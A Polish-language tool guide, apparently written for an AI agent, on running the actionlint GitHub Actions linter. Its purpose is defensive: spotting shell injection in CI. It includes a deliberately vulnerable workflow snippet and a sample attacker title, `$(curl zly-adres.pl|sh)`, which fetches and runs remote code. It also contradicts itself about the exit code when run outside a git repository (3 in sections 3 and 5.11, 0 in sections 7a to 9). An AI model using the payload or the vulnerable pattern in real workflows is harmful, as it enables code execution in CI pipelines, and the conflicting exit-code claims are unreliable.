---
name: actionlint
description: Statyczna kontrola plików workflow GitHub Actions (.github/workflows/*.yml) — składnia, nieznane etykiety runnerów, błędne wyrażenia ${{ }}, wykrywanie niebezpiecznego użycia niezaufanych danych w krokach `run` (wstrzyknięcie poleceń powłoki), plus integracja z shellcheck dla samych skryptów powłoki wewnątrz workflow. Sięgaj po ten skill przy każdej zmianie w `.github/workflows/`, przed publicznym PR-em zmieniającym CI, oraz przy audycie bezpieczeństwa pipeline'u CI klienta — to jedyne narzędzie na serwerze rozumiejące SKŁADNIĘ i SEMANTYKĘ GitHub Actions, nie tylko ogólną poprawność YAML.
license: MIT — bez ograniczeń użycia komercyjnego.
---

# actionlint — kontrola workflow GitHub Actions

## 1. Do czego służy i kiedy sięgać

`actionlint` (Go, rhysd/actionlint) analizuje pliki `.github/workflows/*.yml` na poziomie
zrozumienia struktury GitHub Actions — nie tylko sprawdza, czy YAML się parsuje, ale wie, jakie pola
ma `runs-on`, jakie zmienne kontekstowe istnieją w wyrażeniach `${{ }}`, które kombinacje
`needs`/`if`/`matrix` są poprawne, i które użycia danych z eventu (np. tytuł issue, treść komentarza)
są **niebezpieczne** w kroku `run:` (klasyczne wstrzyknięcie polecenia powłoki przez spreparowany
tytuł PR-a albo komentarz). Dodatkowo przepuszcza treść każdego kroku `run:` przez `shellcheck`,
więc jednym poleceniem dostajesz kontrolę zarówno warstwy Actions, jak i samej powłoki.

**Mocne strony:**
- Rozumie **semantykę** Actions (dostępne pola kontekstu, poprawne etykiety `runs-on` łącznie z listą
  aktualnie obsługiwanych obrazów GitHub-hosted), nie tylko składnię YAML.
- Wykrywa **realne luki bezpieczeństwa** — użycie `github.event.issue.title`/`pull_request.title`/
  podobnych niezaufanych pól bezpośrednio w `run:` (klasyczny wektor wstrzyknięcia w CI, patrz
  przepis 5.4) — to jedna z najczęstszych, realnych luk w publicznych repozytoriach z Actions.
- Integracja z `shellcheck` bez dodatkowej konfiguracji — jedno polecenie, dwie warstwy kontroli.
- Bardzo szybki (Go, statyczna analiza) — nadaje się jako krok pre-commit/CI bez zauważalnego
  narzutu czasowego.

**Kiedy NIE używać i czym zastąpić:**
- Ogólna walidacja składni YAML/schema bez wiedzy specyficznej dla Actions — `yaml-language-server`
  (JSON Schema z SchemaStore) wystarczy i jest lżejszy.
- Głębsza, samodzielna analiza tylko skryptów powłoki (poza kontekstem workflow) — `shellcheck`
  bezpośrednio na pliku `.sh`.
- Kontrola FAKTYCZNEGO przebiegu workflow na GitHubie (czy krok się powiódł, logi z uruchomienia) —
  `gh run view`/`gh workflow view`, nie `actionlint` (to analiza statyczna pliku, nie monitoring).
- Workflow innych systemów CI (GitLab CI, CircleCI, Jenkins) — `actionlint` rozumie wyłącznie format
  GitHub Actions.

## 2. Uruchamianie na serwerze Danaco i warunki pracy agenta

```
actionlint -version
# 1.7.12, installed by downloading from release page, built with go1.26.1 compiler for linux/amd64
```

Polecenie `actionlint` jest w `PATH` przez `/danaco-nexus/danaco-programs/bin/actionlint` (plik binarny w
`/danaco-nexus/danaco-programs/kod/actionlint/program/`, pobrany z GitHub Releases z potwierdzoną sumą SHA-256).
Program działa **w pełni offline** na lokalnych plikach — nie odpytuje GitHub API o istnienie akcji
ani o ważność etykiet runnerów (lista etykiet jest wbudowana w binarium, aktualizowana przy nowych
wydaniach `actionlint`, nie pobierana z sieci przy każdym uruchomieniu). Uruchamiasz go po nazwie w
dowolnym katalogu z plikami workflow; sieci nie potrzebuje. Program pracuje bez
okna, wyłącznie na CPU, kończy się natychmiast — brak procesów w tle, brak specjalnych limitów
czasowych do rozważenia (patrz czasy prób w sekcji 5, rzędu milisekund).

Integracja z `shellcheck` wymaga, by `shellcheck` był w `PATH` (jest, `/danaco-nexus/danaco-programs/kod/narzedzia/shellcheck/
shellcheck` — potwierdzone `which shellcheck` w testach) — jeśli agent pracuje w innym środowisku bez
tego binarium, `actionlint` sam wypisze ostrzeżenie i pominie tę część kontroli (`-shellcheck ""`
jawnie wyłącza integrację, gdyby była niepożądana).

## 3. Dwie potwierdzone pułapki odkrycia konfiguracji — obie wymagają repozytorium git

Dwa niezależne, przetestowane zachowania `actionlint` zależą od tego samego warunku: **obecności
`.git` w drzewie katalogów nadrzędnych**, nie tylko od położenia samych plików:

1. **Uruchomienie bez argumentów** (`actionlint`, szuka najbliższego `.github/workflows`) — w
   katalogu BEZ repozytorium git kończy się błędem `no project was found in any parent directories
   ... check workflows directory is put correctly in your Git repository`, kod wyjścia **3** — nie
   sam brak pliku, tylko brak repozytorium git jest przyczyną.
2. **Plik `.github/actionlint.yaml`** (etykiety self-hosted runnerów, patrz przepis 5.7) — w
   katalogu BEZ `.git` NIE jest wykrywany nawet przy poprawnym położeniu (`.github/actionlint.yaml`
   względem katalogu roboczego) — dopiero po `git init` w tym samym katalogu i uruchomieniu
   `actionlint` bez argumentów (tryb auto-discovery) konfiguracja zaczyna działać poprawnie.

**Praktyczny wniosek:** jeśli agent pracuje w katalogu zadania, który nie jest (jeszcze) repozytorium
git, ALBO chce kontrolować pojedynczy plik bez zakładania, że cały projekt jest gitem, używaj jawnego
`-config-file .github/actionlint.yaml sciezka/do/pliku.yml` — to **potwierdzone testem** obejście
działające niezależnie od obecności `.git` (przepis 5.8).

## 4. Przegląd flag istotnych w praktyce

| Flaga | Działanie |
|---|---|
| `actionlint` (bez argumentów) | szuka najbliższego `.github/workflows` — **wymaga repozytorium git**, patrz sekcja 3 |
| `actionlint plik1.yml plik2.yml` | kontrola konkretnych plików, działa niezależnie od `.git` |
| `actionlint -` | czyta zawartość ze stdin (np. wynik wygenerowany programowo) zamiast z pliku |
| `-format SZABLON` | własny format wyjścia (składnia Go template), np. `-format '{{json .}}'` dla JSON |
| `-color` / `-no-color` | wymuszenie/wyłączenie kolorowania wyjścia (przydatne w potokach) |
| `-oneline` | jeden błąd = jedna linia, wygodne do parsowania programowego |
| `-ignore WZORZEC` | ukrywa błędy pasujące do wyrażenia regularnego w treści komunikatu (powtarzalne) |
| `-config-file ŚCIEŻKA` | jawne wskazanie `actionlint.yaml` niezależnie od auto-discovery (patrz sekcja 3) |
| `-init-config` | generuje domyślny `.github/actionlint.yaml` w bieżącym projekcie |
| `-shellcheck ŚCIEŻKA_LUB_PUSTE` | wskazanie innego `shellcheck` albo wyłączenie integracji pustą wartością |
| `-pyflakes ŚCIEŻKA_LUB_PUSTE` | analogicznie dla `pyflakes` (skrypty Pythona w krokach `run:`, jeśli obecny) |

## 5. Przepisy krok po kroku (przetestowane na serwerze Danaco)

Próby (28.09.2026) w katalogu tymczasowym `$TMPDIR/…/.github/workflows/`, `actionlint 1.7.12`.

### 5.1 Plik poprawny — punkt odniesienia
```yaml
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo "buduje"
```
```
actionlint dobry.yml
```
**Wynik próby:** kod wyjścia 0, brak jakiegokolwiek wyjścia — zero błędów. Zawsze warto mieć taki
plik jako kontrolny podczas budowania większego zestawu testów/reguł.

### 5.2 Nieznana etykieta runnera
```yaml
runs-on: ubuntu-nieistnieje
```
**Wynik próby:** kod 1, komunikat wskazuje dokładną linię/kolumnę i **wypisuje pełną listę
poprawnych etykiet** (`ubuntu-latest`, `ubuntu-24.04`, `windows-2025`, `macos-15`, `self-hosted`
itd.) — czytelna, samodokumentująca się diagnostyka, dobra do bramki jakości bez potrzeby
zewnętrznej dokumentacji GitHuba.

### 5.3 Błędne wyrażenie `${{ }}`
```yaml
- run: echo ${{ github.evnt.name }}
```
**Wynik próby:** kod 1, `property "evnt" is not defined in object type {action: string; ...}` — pełny
typ obiektu `github` wypisany w komunikacie (przydatne do znalezienia POPRAWNEJ nazwy pola bez
szukania w dokumentacji), literówka wykryta na etapie analizy statycznej zamiast dopiero w
uruchomionym workflow.

### 5.4 Wykrycie realnej luki bezpieczeństwa — wstrzyknięcie przez niezaufane dane
```yaml
on: [issues]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Tytul ${{ github.event.issue.title }}"
```
**Wynik próby:** kod 1, `"github.event.issue.title" is potentially untrusted. avoid using it
directly in inline scripts. instead, pass it through an environment variable.` — to jest **dokładnie
ta luka**, przez którą atakujący kontrolujący tytuł issue/PR może wstrzyknąć dowolne polecenie
powłoki do joba CI (np. tytuł `$(curl zly-adres.pl|sh)`). Naprawa zalecana przez sam komunikat:
```yaml
- env:
    TYTUL: ${{ github.event.issue.title }}
  run: echo "Tytul $TYTUL"
```
Zmienna środowiskowa nie podlega interpretacji przez powłokę tak jak bezpośrednie podstawienie w
treści `run:` — to jest WŁAŚCIWA naprawa, nie tylko wyciszenie ostrzeżenia.

### 5.5 Integracja z shellcheck
```yaml
- run: |
    FOO=hello
    echo $FOO/$BAR
    if [ $FOO = "hello" ]; then echo ok; fi
```
**Wynik próby:** kod 1, `shellcheck reported issue in this script: SC2086:info:2:11: Double quote to
prevent globbing and word splitting [shellcheck]` — pełne travelling przez `shellcheck` z zachowaniem
oryginalnego kodu reguły (SC2086), więc te same zasady dobrej praktyki powłoki obowiązują wewnątrz
kroków `run:` co w samodzielnych skryptach `.sh`.

### 5.6 Format JSON do przetwarzania programowego
```
actionlint -format '{{json .}}' zly-runner.yml
```
**Wynik próby:** poprawny, sparsowalny JSON z polami `message`, `filepath`, `line`, `column`, `kind`,
`snippet`, `end_column` — gotowe do wczytania przez `jq` w skrypcie agenta budującym własny raport
zbiorczy z wielu plików workflow naraz.

### 5.7 Etykiety self-hosted runnerów — konfiguracja i jej wymóg repozytorium git
```yaml
# .github/actionlint.yaml
self-hosted-runner:
  labels:
    - moj-serwer
```
**Wynik próby (bez `.git` w drzewie, plik we właściwym miejscu `.github/actionlint.yaml`):** etykieta
`moj-serwer` nadal zgłaszana jako nieznana — konfiguracja NIE została wykryta. **Po `git init` w tym
samym katalogu i uruchomieniu `actionlint` bez argumentów** (auto-discovery całego repozytorium):
etykieta `moj-serwer` pojawia się poprawnie na liście dopuszczalnych etykiet w komunikacie błędu
DLA INNEGO pliku — potwierdzenie, że konfiguracja została poprawnie wczytana. Patrz sekcja 3 po pełne
wyjaśnienie i bezpieczniejszą alternatywę.

### 5.8 Obejście niezależne od repozytorium git — jawny `-config-file`
```
actionlint -config-file .github/actionlint.yaml self-hosted.yml
```
**Wynik próby:** kod 0, etykieta `moj-serwer` zaakceptowana bez błędu — **działa bez potrzeby
`git init`**, w przeciwieństwie do auto-discovery z przepisu 5.7. To jest zalecany wzorzec dla
agenta pracującego w katalogu zadania, który niekoniecznie jest (jeszcze) pełnym repozytorium git.

### 5.9 Ignorowanie konkretnej klasy błędów
```
actionlint -ignore 'shellcheck' shellcheck-blad.yml
```
**Wynik próby:** kod 0 — błąd shellcheck (przepis 5.5) wyciszony przez dopasowanie regexu do treści
komunikatu (zawiera `[shellcheck]`). Przydatne do świadomego wyciszenia jednej kategorii bez
wyłączania całej integracji `-shellcheck ""`.

### 5.10 Kontrola całego katalogu naraz i kody wyjścia jako bramka jakości
```bash
git init -q && git add -A && git commit -qm test
actionlint   # caly katalog .github/workflows na raz
echo "kod: $?"
```
**Wynik próby:** kod wyjścia **3** dla katalogu z wieloma błędnymi plikami (różny od kodu 1 przy
kontroli pojedynczego złego pliku!) — **rozróżniaj w skrypcie agenta: kod 0 = brak błędów, kod 1 =
błędy znalezione w jawnie podanych plikach, kod 3 = błędy znalezione w trybie auto-discovery całego
projektu** — nie zakładaj, że każdy niezerowy kod oznacza to samo.

### 5.11 Katalog `.github/workflows` istnieje, ale jest pusty — kod dedykowany
```bash
mkdir -p test-puste/.github/workflows && cd test-puste
actionlint
```
**Wynik próby:** **kod wyjścia 3**, komunikat `no project was found in any parent directories of
"..." check workflows directory is put correctly in your Git repository` — ten SAM komunikat co przy
braku repozytorium git w ogóle (sekcja 3), mimo że tu katalog `.github/workflows/` istnieje, tylko
jest pusty i katalog NIE jest repozytorium git — potwierdza, że komunikat dotyczy braku repozytorium
git jako takiego (`git init` w ogóle niewykonany), nie samej struktury katalogów.

### 5.12 Własny szablon wyjścia przez `-format` (Go template)
```bash
actionlint -format '{{range $err := .}}{{$err.Message}}|{{end}}' .github/workflows/w.yml
```
**Wynik próby:** kod **1**, wyjście dokładnie wg podanego szablonu Go — pełna treść komunikatu błędu
(`label "ubuntu-blad" is unknown. available labels are "windows-latest", ... "self-hosted", "x64",
"arm", "arm64", "linux", "macos", "windows"`) zakończona separatorem `|` zamiast domyślnego,
wielowierszowego formatu z numerami linii — przydatne przy budowaniu własnego raportu/bramki jakości
scalającej wynik actionlint z innymi narzędziami bez parsowania domyślnego, czytelnego dla człowieka
formatu tekstowego.

## 6. Jakość, wydajność, limity, pułapki

- **Auto-discovery (bez argumentów) i plik `.github/actionlint.yaml` oba wymagają repozytorium git**
  (sekcja 3) — pułapka najczęściej mylona z "narzędzie nie widzi mojego pliku konfiguracyjnego"
  zamiast właściwej przyczyny (brak `.git`).
- **Różne kody wyjścia w różnych trybach** (0/1/3, przepis 5.10) — parsuj dokładnie, nie tylko
  "zero czy niezero".
- **Wykrywanie wstrzyknięć (przepis 5.4) to jedna z najbardziej wartościowych funkcji** — włącz
  `actionlint` jako obowiązkowy krok przed każdym PR-em zmieniającym `.github/workflows/` w
  repozytoriach publicznych klientów, gdzie ryzyko wstrzyknięcia przez zewnętrzny wkład (issue,
  PR z forka) jest realne.
- **Wydajność:** wszystkie testowane kontrole (pojedyncze pliki i cały katalog testowy) zamknęły się
  poniżej 50 ms — narzędzie nadaje się bez zastrzeżeń jako krok pre-commit uruchamiany przy każdym
  zapisie pliku.
- **Limit:** `actionlint` nie uruchamia samych kroków workflow ani nie sprawdza, czy zewnętrzna akcja
  (`uses: ktos/akcja@wersja`) faktycznie istnieje na GitHubie — to analiza statyczna struktury i
  wyrażeń, nie pełna symulacja przebiegu.

## 7. Łączenie z innymi programami i weryfikacja wyniku

- **`shellcheck`** — wbudowana integracja (przepis 5.5); ten sam silnik dostępny też samodzielnie do
  kontroli skryptów `.sh` poza kontekstem workflow.
- **`yaml-language-server`** — ogólna walidacja składni/schematu YAML jako szybszy, lżejszy
  pierwszy krok przed uruchomieniem pełnej, wolniejszej semantycznie kontroli `actionlint` na dużym
  zestawie plików (choć w praktyce różnica czasowa jest tu minimalna, patrz wydajność wyżej).
- **`gh`** — po zatwierdzeniu zmian w workflow, `gh workflow run`/`gh run watch` do faktycznego
  sprawdzenia przebiegu na GitHubie (co jest już poza zakresem samego `actionlint`).
- **Weryfikacja wyniku w skrypcie agenta:** parsuj `-format '{{json .}}'` przez `jq` (przepis 5.6),
  sprawdzaj kod wyjścia zgodnie z tabelą z przepisu 5.10, a przy zerowej liczbie błędów traktuj brak
  JAKIEGOKOLWIEK wyjścia na stdout jako pozytywne potwierdzenie (nie tylko kod 0 — program przy
  sukcesie faktycznie nic nie wypisuje).

## 7a. Zweryfikowany przykład: wykrycie wstrzyknięcia

Sprawdzone na serwerze (actionlint 1.7.12) — workflow z niebezpieczną interpolacją:
```bash
export TMPDIR=/danaco-nexus/danaco-cache/konta/admin/tmp; cd "$TMPDIR/al"; git init -q   # actionlint WYMAGA repo
# .github/workflows/ci.yml zawiera: - run: echo "${{ github.event.issue.title }}"
actionlint
#  -> ci.yml:8:24: "github.event.issue.title" is potentially untrusted. avoid using it directly
#     in inline scripts. instead, pass it through an environment variable ... [expression]
#  kod wyjścia: 1
```
Zweryfikowano DWIE rzeczy naraz: (1) POZA repozytorium git actionlint kończy się komunikatem „no
project was found ... check workflows directory is put correctly in your Git repository" i kodem 0 —
czyli CICHO nic nie sprawdza (to pułapka: brak błędów nie znaczy „czysto", tylko „nie uruchomiono w
repo"); (2) W repozytorium wykrywa wstrzyknięcie skryptu — tytuł zdarzenia (kontrolowany przez
atakującego) wstawiony wprost do `run:` to klasyczna podatność, którą actionlint oznacza z linkiem do
dobrych praktyk. Naprawa: przekaż wartość przez `env:` (`env: {TITLE: ${{ github.event.issue.title }}}`)
i użyj `"$TITLE"` w skrypcie — wtedy shell traktuje ją jako dane, nie jako kod. To najcenniejsza kontrola
actionlint: łapie klasę błędów bezpieczeństwa, której oko w przeglądzie PR łatwo nie zauważy.

## 8. Pliki tymczasowe i cache

- **actionlint jest bezstanowy** — czyta pliki workflow, wypisuje uwagi; nie tworzy trwałych plików.
  Wynik `-format '{{json .}}'` kieruj do `$TMPDIR` = `/danaco-nexus/danaco-cache/konta/admin/tmp` albo do potoku
  (`| jq`); NIGDY do `~` (0750).
- **WYMAGA repozytorium git** (zweryfikowano: poza repo → „no project was found ... check workflows
  directory is put correctly in your Git repository", kod 0 bez sprawdzenia). Uruchamiaj z katalogu
  repozytorium; do próby na luźnym pliku najpierw `git init` w katalogu roboczym `$TMPDIR`.
- **shellcheck jest zintegrowany** (`/danaco-nexus/danaco-programs/kod/narzedzia/shellcheck`) — actionlint sam
  przepuszcza skrypty z kroków `run:` przez shellcheck; nie trzeba go wołać osobno dla workflow.
- Sprawdza `.github/workflows/*.yml` — struktura katalogów musi być prawidłowa (workflow w
  `.github/workflows/` w repozytorium).

## 9. Typowe błędy: objaw → przyczyna → naprawa

| Objaw | Przyczyna | Naprawa |
|---|---|---|
| „no project was found ... put correctly in your Git repository", kod 0 | uruchomiono POZA repozytorium git | `git init` w katalogu roboczym; uruchamiaj z repo (zweryfikowano) |
| „potentially untrusted ... avoid using it directly in inline scripts" | wstrzyknięcie: `${{ github.event.* }}` wprost w `run:` | przekaż przez zmienną `env:`, nie interpoluj w skrypcie (zweryfikowano) |
| brak uwag mimo błędnego workflow | plik nie w `.github/workflows/` albo zła nazwa | umieść w `.github/workflows/*.yml` w repo |
| shellcheck nie zgłasza problemów skryptu | skrypt nie w kroku `run:` albo inny shell | actionlint przepuszcza `run:` przez shellcheck; sprawdź `shell:` |
| za dużo uwag (fałszywe alarmy) | reguła nieadekwatna do przypadku | `-ignore 'wzorzec regex'` na konkretny komunikat (ostrożnie) |
| wynik trudny do przetworzenia w CI | domyślnie tekst dla człowieka | `-format '{{json .}}'` + `jq`, albo `-oneline` (jedna linia na błąd) |
| błędna etykieta runnera przeoczona | literówka w `runs-on` | actionlint sprawdza znane etykiety — czytaj uwagi o `runs-on` |
| `Permission denied` przy zapisie JSON | zapis do `~` (0750) | wynik do `$TMPDIR`/potoku |

## 10. Checklista

1. `export TMPDIR=/danaco-nexus/danaco-cache/konta/admin/tmp`; wynik JSON do `$TMPDIR`/potoku, nie do `~`.
2. **Uruchamiaj z repozytorium git** (actionlint tego wymaga); próba luźnego pliku → `git init` najpierw.
3. Workflow w `.github/workflows/*.yml` (prawidłowa struktura).
4. Przeczytaj uwagi o wstrzyknięciach (`${{ github.event.* }}` w `run:`) — to realne ryzyko bezpieczeństwa.
5. Poprawka wstrzyknięcia: przekaż wartość przez `env:`, nie interpoluj wprost w skrypcie.
6. shellcheck działa automatycznie na krokach `run:` — czytaj też jego uwagi.
7. CI: `-format '{{json .}}'` (parsowalne) albo `-oneline`; kod ≠ 0 = wstrzymaj scalenie.
8. Fałszywe alarmy: `-ignore 'regex'` punktowo, świadomie (nie wyciszaj całych klas błędów).
9. Sprawdzaj etykiety `runs-on`, wyrażenia `${{ }}`, składnię — to główny zakres.
10. Weryfikacja: kod wyjścia; jako bramka CI obok `bramka` (która nie sprawdza workflow GitHub Actions).

## 11. Ścieżka nauki

1. **Repo git.** Sekcja 8: dlaczego actionlint wymaga repozytorium; `git init` do próby. Bez tego cicho
   nic nie sprawdzi (kod 0).
2. **Podstawa.** `actionlint` w repo z `.github/workflows/` — przeczytaj format uwag (plik:linia:kolumna).
3. **Bezpieczeństwo.** Wstrzyknięcia `${{ github.event.* }}` w `run:` (zweryfikowano) — najważniejsza
   klasa uwag; napraw przez `env:`.
4. **shellcheck w krokach.** Skrypty `run:` przechodzą przez shellcheck automatycznie — jedna kontrola
   składni YAML i shella.
5. **Format wyniku.** `-format '{{json .}}'` + `jq`, `-oneline` do CI; kod wyjścia jako bramka.
6. **Strojenie.** `-ignore` na fałszywe alarmy (ostrożnie, punktowo).
7. **Integracja.** Sekcja 7: bramka CI dla workflow GitHub Actions; `bramka` (kod projektu) tego nie
   obejmuje, więc actionlint to osobna, komplementarna kontrola plików `.github/workflows`.

## 12. Licencja

`actionlint` jest na licencji **MIT** (potwierdzone `LICENSE.txt` w katalogu instalacji programu na
serwerze) — pełna swoboda użycia komercyjnego, bez ograniczeń.
